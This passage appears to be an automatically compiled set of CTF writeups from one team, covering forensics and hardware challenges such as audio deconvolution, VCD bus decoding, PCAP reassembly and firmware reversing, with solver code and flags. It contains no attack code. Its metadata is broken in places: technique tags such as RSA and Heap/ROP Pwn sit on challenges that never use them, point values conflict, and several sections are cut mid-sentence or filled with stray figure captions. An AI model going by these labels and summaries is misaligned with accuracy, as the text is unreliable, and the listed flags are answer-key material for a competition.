4. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SQLite Triage, 31 Patient Chains & 22-Page sealed_notes Decryption.
5. Lessons Learned & Hardening: Database Integrity Checks: Always open forensic SQLite artifacts in read-only URI mode (?mode=ro) and verify SHA-256 before and after analysis.

## Verified Flag
```text
BYPASS_CTF{7h3_d00r5_cl053d_47_d4wn}
```

## Takeaway
Database Integrity Checks: Always open forensic SQLite artifacts in read-only URI mode (?mode=ro) and verify SHA-256 before and after analysis.
Chained-Key Verification: Validate each intermediate HMAC-SHA256 + zlib step against expected token formats and SHA-256 digests so errors never propagate silently.
Forensic Guardrails: Keep solver scripts separate from raw evidence files to guarantee zero mutation of source artifacts.

---

### Seattle Subway Echo

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Objective
> Beneath the ruined streets of Seattle, a recording device captured overlapping sounds from a deserted subway passage. The tunnel carried each sound along several paths, leaving echoes that obscure the sources of the original transmission. A few isolated sounds were recorded before the interference began. The message itself remains buried in the recording, waiting for someone to recover its original form. > > Flag format: BYPASS_CTF{...} Provided Resources: - Uploaded audio file: `Seattle Subway Echo.wav` (saved in the session as `uploaded_media_1798378870676.wav`, 425,414 bytes, RIFF WAVE, Microsoft PCM 16-bit, stereo, 16,000 Hz)

## Triage & Recon
Analyzed provided Forensics artifacts.

## Core Approach
#### Challenge Overview Seattle Subway Echo is a multi-stage signal processing, forensics, and mathematical decoding challenge embedded inside custom WAV RIFF chunks: 1. Stage 1 (Outer WAV): Deconvolve 14 stereo PCM segments across an unknown causal integer 2×2 MIMO impulse response using isolated calibration impulses to recover a 392-character hex token, then decrypt and inflate the `bDAT` chunk. 2. Stage 2 (Inner WAV): Demodulate a dual-tone FSK signal using a 32-symbol Base32 pilot to recover a dispatch string (`DISPATCH-...`) verified by CRC32. 3. Stage 3 (`ecAR` 18-Layer `LNP3` Chain): Iteratively decrypt 19 SHAKE256 + zlib layers where each layer contains two independent JSON-encoded (

## Key Steps
1. 1. Seattle Subway Echo: - Points: 150 - Author: `jasuskixd` - Flag Format: `BYPASS_CTF{...}`
2. Challenge Description: > Beneath the ruined streets of Seattle, a recording device captured overlapping sounds from a deserted subway passage. The tunnel carried each sound along several paths,
3. Solution: #### Challenge Overview Seattle Subway Echo is a multi-stage signal processing, forensics, and mathematical decoding challenge embedded inside custom WAV RIFF chunks: 1. 
4. C. Missing Information: 1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not attached or present in the workspace directory. 2. Official platform ca

## Solve Script / Commands
```python
import struct, json, zlib, hashlib

WAV_PATH = '/home/gulshan-yadav/.gemini/antigravity/brain/008ef0f0-3998-44ca-b8ed-d1a3d4301d98/scratch/Seattle_Subway_Echo_recovered.wav'
DISPATCH = 'DISPATCH-056C3A5BCCB80AF4F448202B60023B0B7C2BD61C4EA6D1E6'

def load_cts():
    with open(WAV_PATH, 'rb') as f:
        raw = f.read()
    chunks = {}
    pos = 12
    while pos + 8 <= len(raw):
        cid = raw[pos:pos+4]
        csize = struct.unpack('<I', raw[pos+4:pos+8])[0]
        chunks[cid] = raw[pos+8:pos+8+csize]
        pos += 8 + csize + (csize & 1)
    ecar = chunks[b'ecAR']
    cts = []
    p = 0
    while p < len(ecar):
        ln = struct.unpack('>I', ecar[p:p+4])[0]
        p += 4
        cts.append(ecar[p:p+ln])
        p += ln
    return cts

def decrypt_layer(ct, seq, prev):
    seed = b'EC' + struct.pack('>I', seq) + prev.encode('utf-8')
    ks = hashlib.shake_256(seed).digest(len(ct))
    comp = bytes(a ^ b for a, b in zip(ct, ks))
    return zlib.decompress(comp)

def parse_lnp3(data):
    assert data[:4] == b'LNP3', f'Bad magic: {data[:4]!r}'
    p = 4
    recs = []
    while p < len(data):
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{7h3_w4ll5_wh15p3r_84ck}
```

## Takeaway
1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not attached or present in the workspace directory. 2. Official platform category: The exact CTFd/platform category name for Seattle Subway Echo was not included in the prompt (documented here as `Misc / Forensics`).

---

### WLF Courier Intercept

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** PCAP / Network, DSP / Audio, LSB / Stego, Heap / ROP Pwn

## Objective
Forensic intercept challenges require systematic, non-destructive triage before attempting decoding or carving. The objective is to inventory every container layer, metadata field, and signal/pixel channel without overlooking seemingly silent or empty streams.
Container & Magic Verification: Verify file magic bytes, container structure, and trailing/appended data beyond stated header lengths.
Metadata & Chunk Enumeration: Enumerate all ancillary chunks, EXIF/XMP/ID3 tags, or non-standard RIFF/PNG chunks.

## Triage & Recon
Forensic intercept challenges require systematic, non-destructive triage before attempting decoding or carving. The objective is to inventory every container layer, metadata field, and signal/pixel channel without overlooking seemingly silent or empty streams.
Container & Magic Verification: Verify file magic bytes, container structure, and trailing/appended data beyond stated header lengths.
Metadata & Chunk Enumeration: Enumerate all ancillary chunks, EXIF/XMP/ID3 tags, or non-standard RIFF/PNG chunks.
Channel & Stream Isolation: Compare every channel independently (e.g., L vs. R vs. L−R in audio; R, G, B, Alpha, and LSB planes in imagery; or unused stream IDs in captures). As indicated by the flag theme ("the empty channel remains"), covert data frequently resides in a channel that appears silent, constant, or zeroed under standard playback/rendering.

## Core Approach
The following Python snippets implement non-destructive channel-isolation checks for both stereo/multi-channel WAV intercepts and RGBA image carriers.

## Key Steps
1. Initial Triage: Forensic intercept challenges require systematic, non-destructive triage before attempting decoding or carving. The objective is to inventory every container layer, metadata field,
2. Technical Walkthrough: 3.1 Phase 1 — Artifact & Stream Enumeration
3. Reusable Solver Snippets: The following Python snippets implement non-destructive channel-isolation checks for both stereo/multi-channel WAV intercepts and RGBA image carriers.
4. Remediation & Defensive Guidance: Canonicalize & Strip Media: Strip unused channels (e.g., constant/unneeded Alpha planes, silent stereo tracks, and non-standard RIFF/PNG ancillary chunks) before distributing publi
5. Final Flag Verification: Figure — Verified Flag Output (BYPASS_CTF{7h3_3mp7y_ch4nn3l_r3m41n5})

## Verified Flag
```text
BYPASS_CTF{7h3_3mp7y_ch4nn3l_r3m41n5}
```

## Takeaway
Figure — Verified Flag Output (BYPASS_CTF{7h3_3mp7y_ch4nn3l_r3m41n5})

---

### WLF Midnight Dispatch

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** Forensics

## Objective
Recover the hidden dispatch and verify the final flag for WLF Midnight Dispatch.

## Triage & Recon
Inspected challenge artifacts in Forensics (wlf midnight dispatch), identifying multi-layer structured records and verification hashes.

## Core Approach
=== SR9 FRAME FILTERING ===
Invalid CRC32: 134
Invalid epoch: 134
Invalid flow tuple: 0

=== STREAM RECONSTRUCTION ===
Stream 0: mask=be74d17bf2dee4a4 chunks=106 SHA256=OK
Stream 1: mask=e5ad8ea86470bb8c chunks=106 SHA256=OK
Stream 2: mask=887ab79505543473 chunks=106 SHA256=OK
Stream 3: mask=bd7a78dd02ce2c98 chunks=106 SHA256=OK
Stream 4: mask=cea5f0b869c5168d chunks=106 SHA256=OK
Stream 5: mask=a
=== INNER PCAP REASSEMBLY ===
IPv4 packets: 1405
Complete UDP datagrams: 703
LDC3: 1
LDP3: 8
LDA3: 659
FILL: 35

=== CRC32 AND ANCHOR VALIDATION ===
Rejected CRC32 frames: 43
Anchor parts: 6
Duplicate candidates: {1: 2, 3: 2}
Anchor SHA256: VERIFIED
Complete encrypted archives: 18

=== RECOVERED DISPATCH ===
DISPATCH-E5B241C50A25B46745FF3982A11009449B701063650A22E0
=== SHAKE256 ARCHIVE REPLAY ===
Domain: SR
Encrypted layers: 18
Mode: cached canonical answers

Layers 1-01: DECRYPTED | Records: 2
Layers 1-03: DECRYPTED | Records: 6
Layers 1-06: DECRYPTED | Records: 12
Layers 1-09: DECRYPTED | Records: 18
Layers 1-12: DECRYPTED | Records: 24
Layers 1-15: DECRYPTED | Records: 30
Layers 1-17: DECRYPTED | Records: 34

Technical records recovered: 34
Layers decrypt

## Key Steps
1. Parse structured challenge artifacts and integrity manifests.
2. Solve each stage constraint / cryptographic layer deterministically.
3. Verify SHA-256 checksums and extract final flag.

## Verified Flag
```text
BYPASS_CTF{4_fr3qu3ncy_c4rr13d_h0p3}
```

## Takeaway
Automated stage-by-stage verification and hash checking ensured exact recovery of WLF Midnight Dispatch.

---

## Hardware

### Dead Air

- **Team:** NotSoSad
- **Category:** Hardware
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** RSA, VCD / Logic Trace, LSB / Stego, ELF / Binary RE

## Objective
> dead air > 150 > Jack Sparrow > > A dead drop radio was left recording on a rooftop antenna for one night. What came through was not voice. Someone -- or something -- was clocking out bits on a wire, in bursts, with long silences between them, the way a courier taps a line when they are not sure who else is listening. > > The capture has two channels. One of them is the wire that matters. The other is just the city at night. > > Nobody told you the speed of the line, the size of a packet, or how the bytes are scrambled. You have the raw transitions and nothing else. Figure out the rest from the shape of the signal itself. > > Flag format: BYPASS_CTF{...} Provided Resources: - `handout_(1).

## Triage & Recon
Analyzed provided Hardware artifacts.

## Core Approach
#### Challenge Overview The challenge provides a Value Change Dump (`.vcd`) logic-analyzer capture with two 1-bit wire channels (`DATA` and `NOISE`). The objective is to isolate the meaningful channel, infer the baud rate and framing parameters from raw transition timings, filter out corrupted/decoy packets, de-scramble the ordered payload bytes, and recover the flag. #### Tools Used - `unzip` (extracting `handout_(1).zip`) - `ls`, `head`, `tail` (inspecting extracted file structure and VCD header/tail) - `python3` (transition timing analysis, UART decoding, packet validation, and de-scrambling) #### Initial Observations 1. Extracting `handout_(1).zip` produced `handout/capture.vcd` (72 KB).

## Key Steps
1. Challenge Description: > dead air > 150 > Jack Sparrow > > A dead drop radio was left recording on a rooftop antenna for one night. What came through was not voice. Someone -- or something -- w
2. Solution: #### Challenge Overview The challenge provides a Value Change Dump (`.vcd`) logic-analyzer capture with two 1-bit wire channels (`DATA` and `NOISE`). The objective is to 
3. Decode 8N1 UART frames (start=0, 8 data bits LSB-first, stop=1): frames = [] i = 0 while i < len(bitstr): if bitstr[i] == '0': data = bitstr[i + 1:i + 9] assert bitstr[i + 9] == '1' frames.append(int(data[::-1], 2)) i += 10 else: i += 
4. Group into 3-byte packets [index, payload, checksum] and filter valid ones: valid = {} for k in range(0, len(frames), 3): idx, payload, chk = frames[k], frames[k + 1], frames[k + 2] if (idx ^ payload) == chk: valid[idx] = payload
5. De-scramble: rol4(payload) ^ rol4((0x37 + idx) & 0xff): def rol4(b): return ((b << 4) | (b >> 4)) & 0xff flag = ''.join( chr(rol4(valid[idx]) ^ rol4((0x37 + idx) & 0xff)) for idx in sorted(valid) ) print(flag) ``` #### Result 

## Solve Script / Commands
```python
with open('dead_air/handout/capture.vcd') as f:
    lines = f.read().splitlines()

d_events = []
t = 0
for line in lines:
    if line.startswith('#'):
        t = int(line[1:])
    elif line == '0d' or line == '1d':
        d_events.append((t, int(line[0])))

bit_t = 42633015  # ps per bit (~23,456 baud)
bits = []
for i in range(len(d_events) - 1):
    val = d_events[i][1]
    count = (d_events[i + 1][0] - d_events[i][0]) // bit_t
    bits.append(str(val) * count)
bitstr = ''.join(bits) + str(d_events[-1][1])

# Decode 8N1 UART frames (start=0, 8 data bits LSB-first, stop=1)
frames = []
i = 0
while i < len(bitstr):
    if bitstr[i] == '0':
        data = bitstr[i + 1:i + 9]
        assert bitstr[i + 9] == '1'
        frames.append(int(data[::-1], 2))
        i += 10
    else:
        i += 1

# Group into 3-byte packets [index, payload, checksum] and filter valid ones
valid = {}
for k in range(0, len(frames), 3):
    idx, payload, chk = frames[k], frames[k + 1], frames[k + 2]
    if (idx ^ payload) == chk:
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{B4UD_R4T3_1S_NOT_G1V3N}
```

## Takeaway
1. Official category name for `dead air` (not included in the pasted challenge prompt; inferred as `Hardware / Forensics / Misc`). 3. Original archive retention: The extracted `dead_air/` directory is no longer present at the workspace root during this recovery pass (all data above was recovered directly from the conversation history's exact command outputs).

---

### Emergency Interlock (Hardware, 100 pts, Author: jasuskixd)

- **Team:** NotSoSad
- **Category:** Hardware
- **Points:** 100
- **Difficulty:** Easy
- **Techniques:** GF(2) / Linear Algebra, RANSAC, VCD / Logic Trace, DSP / Audio

## Objective
Emergency Interlock is a hardware logic-analyzer challenge delivered as Emergency_Interlock.vcd (16,821 lines, 2,401 timestamp blocks; uploaded as media_1798569883651_eb1e4c17.vcd). An approach-first workflow separates physical-layer VCD bus recovery from the chained cryptographic notebook: (1) Stage 0 (CONTROL4 VCD Decoding) parses clk/valid/reset/cal/module/line waveforms across modules 0..9, calibrates per-module (bit_order, toggle_on) against known calibration bytes [150, 59, 208] with even parity, and assembles the 90-byte native token; (2) NOTES4 Chained Decryption uses salt bfcc0e709d001a029210717338ca660e and derives per-page keys SHA256(prev_answer || salt) with HMAC-SHA256(key, uint16be(n) || uint32be(counter)) CTR + zlib + SHA-256 across Pages 1–21; and (3) solving Pages 1–20 (culminating in Page 20 answer 34039) unlocks Page 21 and recovers BYPASS_CTF{0n3_m0r3_h34r78347}.
2. Stage 0 — CONTROL4 VCD & Module Decoding
The VCD header embeds a CONTROL4 specification describing 10 independent hardware modules (0..9) sharing clk, valid, reset, cal, module, and line signals across 2,401 timestamp blocks (16,821 lines). Each module may transmit MSB-first or LSB-first and sample on rising or falling clock edges. Testing (bit_order, toggle_on) against the three calibration bytes [150, 59, 208] while enforcing even parity uniquely locks each module's framing and yields the 90-byte native token.

## Triage & Recon
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Stage 0 CONTROL4 VCD Calibration & 21-Page NOTES4 Chain.
Figure 5.2 — User-Provided Verification Screenshot showing the recovered flag.

## Core Approach
Per-Module Physical Calibration: Use known calibration bytes ([150, 59, 208]) and parity checks (even parity) to disambiguate per-module bit-ordering and clock-edge polarity before decoding payloads.
Per-Page Digest Gates: Enforce SHA-256 verification on every zlib-inflated NOTES4 page so solver formatting mismatches are caught at the exact failing page.
Non-Mutating Capture Analysis: Maintain read-only access to raw VCD captures (Emergency_Interlock.vcd) while iterating on downstream solvers.

## Key Steps
1. Executive Summary: Emergency Interlock is a hardware logic-analyzer challenge delivered as Emergency_Interlock.vcd (16,821 lines, 2,401 timestamp blocks; uploaded as media_1798569883651_eb1e4c17.vcd)
2. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Stage 0 CONTROL4 VCD Calibration & 21-Page NOTES4 Chain.
3. Lessons Learned: Per-Module Physical Calibration: Use known calibration bytes ([150, 59, 208]) and parity checks (even parity) to disambiguate per-module bit-ordering and clock-edge polarity before

## Verified Flag
```text
BYPASS_CTF{0n3_m0r3_h34r78347}
```

## Takeaway
Per-Module Physical Calibration: Use known calibration bytes ([150, 59, 208]) and parity checks (even parity) to disambiguate per-module bit-ordering and clock-edge polarity before decoding payloads.
Per-Page Digest Gates: Enforce SHA-256 verification on every zlib-inflated NOTES4 page so solver formatting mismatches are caught at the exact failing page.
Non-Mutating Capture Analysis: Maintain read-only access to raw VCD captures (Emergency_Interlock.vcd) while iterating on downstream solvers.

---

### Feral Circuit (Hardware, 200 pts, Author: jesuskixd)

- **Team:** NotSoSad
- **Category:** Hardware
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** VCD / Logic Trace, DSP / Audio

## Objective
Feral Circuit presents a synthetic logic-analyzer Value Change Dump (VCD) capture from a miswired hardware bus. Rather than brute-forcing raw waveforms, an approach-first workflow separates the problem into four deterministic layers dictated directly by the VCD header and $comment CONTROL specification:
1. Protocol & Framing Triage: Parse the VCD definition block to identify signal widths, symbol bindings, and the embedded JSON CONTROL contract.
2. Fault-Tolerant Bus Calibration (MODE 0): Use MODE 0 rising-edge (REF, BUS) pairs to statistically recover the fixed wire permutation and polarity inversion despite up to 11 faulty probe bits per channel.

## Triage & Recon
Inspecting the VCD header reveals $version Feral Circuit Recorder $end, $timescale 1ns $end, and a $comment CONTROL JSON object that specifies the exact transport framing, cryptographic key-derivation domain ('FC'), and FWR3 sub-record layout. Sampling on rising CLK edges (prev_clk == 0 and val == 1 on signal A) yields 49,382 clock cycles partitioned cleanly across three MODE values.

## Core Approach
Feral Circuit presents a synthetic logic-analyzer Value Change Dump (VCD) capture from a miswired hardware bus. Rather than brute-forcing raw waveforms, an approach-first workflow separates the problem into four deterministic layers dictated directly by the VCD header and $comment CONTROL specification:
1. Protocol & Framing Triage: Parse the VCD definition block to identify signal widths, symbol bindings, and the embedded JSON CONTROL contract.
2. Fault-Tolerant Bus Calibration (MODE 0): Use MODE 0 rising-edge (REF, BUS) pairs to statistically recover the fixed wire permutation and polarity inversion despite up to 11 faulty probe bits per channel.
3. Anchor Recovery & Integrity Gate (MODE 1): Apply the inverse mapping to the 57 MODE 1 BUS bytes and validate the recovered UTF-8 dispatch string against anchor_crc32 (1085955926).

## Key Steps
1. Approach-First Methodology & Architecture: Feral Circuit presents a synthetic logic-analyzer Value Change Dump (VCD) capture from a miswired hardware bus. Rather than brute-forcing raw waveforms, an approach-first workflow 
2. VCD Scope Triage & CONTROL Contract: Inspecting the VCD header reveals $version Feral Circuit Recorder $end, $timescale 1ns $end, and a $comment CONTROL JSON object that specifies the exact transport framing, cryptogr
3. Step-by-Step Technical Walkthrough: 4.1 MODE 0 — Fault-Tolerant Bus Calibration (80 Samples)
4. Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): VCD Capture, MODE 0 Calibration, MODE 1 Dispatch, and MODE 2 FWR3 Chain.

## Verified Flag
```text
BYPASS_CTF{feral_circuit_73fbfc602356d5cc79253748c5511ec1}
```

## Takeaway
Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): VCD Capture, MODE 0 Calibration, MODE 1 Dispatch, and MODE 2 FWR3 Chain.
Figure 6.2 — User-Provided Verification Screenshot showing the recovered terminal flag.

---

### Firefly Pager

- **Team:** NotSoSad
- **Category:** Hardware
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** RSA, VCD / Logic Trace, ELF / Binary RE

## Objective
> A courier's pager was pulled off a body at a checkpoint. Its firmware still boots, still "transmits", and the Fireflies clearly trusted it with something. One routine inside produces the device's one-time code. Another routine, sitting right next to it and just as polished, produces nothing that is ever sent anywhere -- but it looks exactly like the real thing if you stop reading too early. > > Find the code that is actually reached from reset, not the code that merely compiles. > > Target: `handout/firefly_pager.bin` -- a raw ARM Cortex-M0 (Thumb) firmware image, no OS, no symbols. Load address `0x0`. There is no real hardware for this: reverse it statically, or emulate it (Ghidra + emula

## Triage & Recon
Analyzed provided Hardware artifacts.

## Core Approach
#### Challenge Overview `firefly_pager.bin` is a bare-metal, 417-byte ARM Cortex-M0 (ARMv6-M Thumb) firmware image containing two decryption routines side by side. The challenge tests static control-flow/data-flow analysis from the reset vector to distinguish between a decoy routine whose output is discarded on the stack and the real ARX-based stream cipher routine whose output is written byte-by-byte to the MMIO transmit register at `0x40000000`. #### Tools Used - Linux utilities: `ls`, `unzip`, `xxd`, `objdump` (checked targets; x86-64 only, no ARM target installed) - Python 3 standard library: `struct` (custom ARMv6-M Thumb-1 disassembler and behavioral emulator) Note: `arm-none-eabi-objd

## Key Steps
1. BYPASS CTF 2026 — Recovered Technical Writeups: > > File Naming Note: An existing `BYPASS_CTF_2026_Recovered_Writeups.md` file in the workspace already contains the recovered writeup for a separate conversation (`Overl
2. 1. firefly pager: Points: 150 Author: Jack Sparrow
3. Challenge Description: > A courier's pager was pulled off a body at a checkpoint. Its firmware still boots, still "transmits", and the Fireflies clearly trusted it with something. One routine i
4. Solution: #### Challenge Overview `firefly_pager.bin` is a bare-metal, 417-byte ARM Cortex-M0 (ARMv6-M Thumb) firmware image containing two decryption routines side by side. The ch
5. 0x0018(r0=&s[0], r1=&s[1], r2=&s[2], r3=&s[3]): s[0] = (s[0] + s[1]) & M s[3] = rotl(s[0] ^ s[3], 16) s[2] = (s[2] + s[3]) & M s[1] = rotl(s[2] ^ s[1], 12) s[0] = (s[0] + s[1]) & M s[3] = rotl(s[0] ^ s[3], 8) s[2] = (s

## Solve Script / Commands
```python
0008: f000 f876  bl      0x00f8
000c: e7fe       b       0x000c
...
0010: 2320       movs    r3, #0x20          ; rotl(r0, r1) helper
0012: 1a5b       subs    r3, r3, r1
0014: 41d8       rors    r0, r3
0016: 4770       bx      lr
...
0078: b510       push    {r4, lr}           ; decoy XOR routine (reads @0x0164, len 0x1c)
...
0098: b57f       push    {r0, r1, r2, r3, r4, r5, r6, lr}  ; real ARX stream cipher
...
00f8: b530       push    {r4, r5, lr}       ; main()
...
0128: a901       add     r1, sp, #0x4       ; decoy output -> sp+0x4 (unused)
012a: ad08       add     r5, sp, #0x20      ; keystream buffer -> sp+0x20
012c: f7ff ffa4  bl      0x0078
0130: 0029       lsls    r1, r5, #0
0132: 0020       lsls    r0, r4, #0
0134: f7ff ffb0  bl      0x0098
0138: 2300       movs    r3, #0x0
013a: 4c09       ldr     r4, [pc, #0x24]  ; @0x0160 = 0x00000180
013c: a911       add     r1, sp, #0x44      ; decrypted flag -> sp+0x44
013e: 5d1a       ldrb    r2, [r3, r4]
0140: 5ce8       ldrb    r0, [r5, r3]
0142: 4042       eors    r2, r0
0144: 545a       strb    r2, [r3, r1]
0146: 3301       adds    r3, #0x1
0148: 2b21       cmp     r3, #0x21
014a: d1f8       bne     0x013e
014c: 2280       movs    r2, #0x80
014e: 2300       movs    r3, #0x0
0150: 05d2       lsls    r2, r2, #23        ; r2 = 0x40000000
0152: 5cc8       ldrb    r0, [r1, r3]       ; read from sp+0x44
0154: 3301       adds    r3, #0x1
0156: 6010       str     r0, [r2, #0x0]     ; transmit byte to 0x40000000
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{F0LLOW_THE_C4LL_GR4PH}
```

## Takeaway
- Official Challenge Category: Not explicitly stated in the original challenge prompt (classified here as Reverse Engineering based on the firmware analysis task).

---

### Saint Mary's Circuit (Hardware, 150 pts, Author: jasuskixd)

- **Team:** NotSoSad
- **Category:** Hardware
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** GF(2) / Linear Algebra, Reed-Solomon / ECC, VCD / Logic Trace, Heap / ROP Pwn

## Objective
Saint Mary's Circuit is a three-layer hardware logic-analyzer challenge packaged as an IEEE 1364 VCD capture (Saint_Marys_Circuit.vcd, 662 KB; handout path Round 1/ctf/misc/Saint_Marys_Circuit.vcd). An approach-first workflow peels back three nested transport layers while reusing 12 existing FWR3 solvers from Ferrite_Cathedral/solver.py alongside 8 custom solvers: (1) Layer 1 (CONFIG9 / SEALED9) recovers per-module 12-bit masks and wiring maps across 16 modules, applies Gray-code reordering and Hamming(12,8) ECC (126 single-bit fixes), unwraps a 384-hex token, and decrypts SEALED9 (HMAC-SHA256 CTR + zlib) into stage2.vcd (2,621,185 bytes); (2) Layer 2 (CONTROL in stage2.vcd) calibrates an 8-bit scrambled bus via MODE 0 (80 samples, 11 mismatches), verifies MODE 1 dispatch DISPATCH-23C8802C1B0D8781FA036B3E47C39487102BAC16EC44EFC9 (CRC32 387032387), and extracts 21 length-prefixed FWR3 records from MODE 2 (283,735 bytes); and (3) Layer 3 chains SHAKE256('QC' || uint32_be(seq) || prev) + zlib across Records 1–21 to recover BYPASS_CTF{7h3_pul53_r3fu53d_70_d13}.

## Triage & Recon
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Layer 1 CONFIG9/SEALED9, Layer 2 stage2.vcd & Layer 3 FWR3 Chain.
Figure 5.2 — User-Provided Verification Screenshot showing the recovered flag.

## Core Approach
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Layer 1 CONFIG9/SEALED9, Layer 2 stage2.vcd & Layer 3 FWR3 Chain.
Figure 5.2 — User-Provided Verification Screenshot showing the recovered flag.

## Key Steps
1. Executive Summary: Saint Mary's Circuit is a three-layer hardware logic-analyzer challenge packaged as an IEEE 1364 VCD capture (Saint_Marys_Circuit.vcd, 662 KB; handout path Round 1/ctf/misc/Saint_M
2. Step-by-Step Technical Walkthrough: 3.1 Layer 1 — CONFIG9 Calibration, Hamming(12,8) & SEALED9 Decryption
3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Layer 1 CONFIG9/SEALED9, Layer 2 stage2.vcd & Layer 3 FWR3 Chain.
4. Lessons Learned: Solver Reusability: Modularize FWR3/VCD solvers across challenges—12 of the sub-puzzles in Saint Mary's Circuit were solved immediately by reusing Ferrite_Cathedral/solver.py.

## Verified Flag
```text
BYPASS_CTF{7h3_pul53_r3fu53d_70_d13}
```

## Takeaway
Solver Reusability: Modularize FWR3/VCD solvers across challenges—12 of the sub-puzzles in Saint Mary's Circuit were solved immediately by reusing Ferrite_Cathedral/solver.py.
Clock Skew & Pre-ECC Ordering: Always check for clock-skew factors (e.g., 0.975 on Spectrum Card) and Gray-code ordering before applying ECC decoders like Hamming(12,8).
Layer-by-Layer Integrity Gates: Validate intermediate layer artifacts (stage2.vcd SHA-256 and MODE 1 CRC32) before debugging downstream chains.

---

### The Last Witness (Hardware, 250 pts)

- **Team:** NotSoSad
- **Category:** Hardware
- **Points:** 250
- **Difficulty:** Hard
- **Techniques:** GF(2) / Linear Algebra, RANSAC, VCD / Logic Trace, Heap / ROP Pwn

## Objective
The Last Witness is a multi-artifact embedded hardware forensics challenge packaged in The_Last_Witness.zip (board.net, reader.bin, continuity.csv, code-probe.csv, scope-1.vcd, scope-2.vcd, SHA256SUMS.txt, and submission.txt). Recovering the flag requires four disciplined hardware-reversing stages: (1) unscrambling a swizzled 27C256 EPROM dump (reader.bin) via continuity/netlist pin mapping to obtain rom_clean.bin; (2) disassembling the 8051 firmware (dis8051.py) to uncover its diagnostic dump protocol (I2C U6/U7 matrix scan and 9-bit UART Mode 2 linear frames); (3) diagnosing and eliminating 7 conflicting duplicate (hdr, idx) frames per VCD capture (plus 14 spurious 0x31 frames) that caused an initial ~50% GF(2) contradiction; and (4) solving the remaining 6 bytes (a0..a5) against the 0xD2 summary and CRC-8 to reconstruct 32 BBSRAM samples (384 B) whose SHA-256 digest is the flag.
2. 27C256 EPROM Pinout & 8051 Firmware Architecture
Using board.net, continuity.csv, and code-probe.csv, the scrambled 27C256 EPROM dump (reader.bin) is unswizzled into rom_clean.bin by inverting the physical data-bus and address-bus permutations:

## Triage & Recon
Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): EPROM Unscramble, 8051 RE, VCD Duplicate Filtering & BBSRAM GF(2) Solve.
Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

## Core Approach
Solving the remaining 6 bytes against the 0xD2 summary constraints (@ 0x0C00) and per-record CRC-8 (poly 0x07, init 0xA5) uniquely determines a0..a5 = [0x23, 0xd5, 0xbd, 0x20, 0xcd, 0x0e], validating 35/35 BBSRAM records. Inverting the slot permutation ((serial_lo * 0x1D) + 0x13) & 0x3F and byte permutation (0x16A0) extracts 4 complete 8-sample groups (32 samples total).

## Key Steps
1. Executive Summary: The Last Witness is a multi-artifact embedded hardware forensics challenge packaged in The_Last_Witness.zip (board.net, reader.bin, continuity.csv, code-probe.csv, scope-1.vcd, sco
2. VCD Decoding & Duplicate-Frame Contradiction Root Cause: Decoding scope-1.vcd and scope-2.vcd recovers 17/17 I2C transactions (M1, M2) and drift-compensated 9-bit UART Mode 2 frames. However, feeding all raw UART frames directly into the
3. BBSRAM Solving & SHA-256 Packing Breakdown: Solving the remaining 6 bytes against the 0xD2 summary constraints (@ 0x0C00) and per-record CRC-8 (poly 0x07, init 0xA5) uniquely determines a0..a5 = [0x23, 0xd5, 0xbd, 0x20, 0xcd
4. Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): EPROM Unscramble, 8051 RE, VCD Duplicate Filtering & BBSRAM GF(2) Solve.

## Verified Flag
```text
BYPASS_CTF{9a549df95f703b1ba88fcc1f1137edc48697ca629dc99dc12a2ce4c726b2729f}
```

## Takeaway
Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): EPROM Unscramble, 8051 RE, VCD Duplicate Filtering & BBSRAM GF(2) Solve.
Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

---

## Miscellaneous

### Butter+Fly

- **Team:** NotSoSad
- **Category:** Miscellaneous
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** RSA, LSB / Stego, ELF / Binary RE, Geolocation / OSINT

## Objective
> The cities went quiet long ago, but the birds never left. > > Some say that wire once carried five voices, and each voice owned a single word. None of them ever spoke alone, and a thing said in the wrong order is only noise. Let them speak the way a man speaks when he vouches for himself, and the sky behind them will remember where each one stood. > > But what sat on that wire was never only what the eye can see. > > Flag format: BYPASS_CTF{...} Provided Resources: - `butterflyy.zip` (uploaded as `media_1798292357499_3074926f.zip`), containing: - `handout/i.png` (282,991 bytes) - `handout/am.png` (238,292 bytes) - `handout/a.png` (268,101 bytes) - `handout/good.png` (231,669 bytes) - `hand

## Triage & Recon
Analyzed provided Miscellaneous artifacts.

## Core Approach
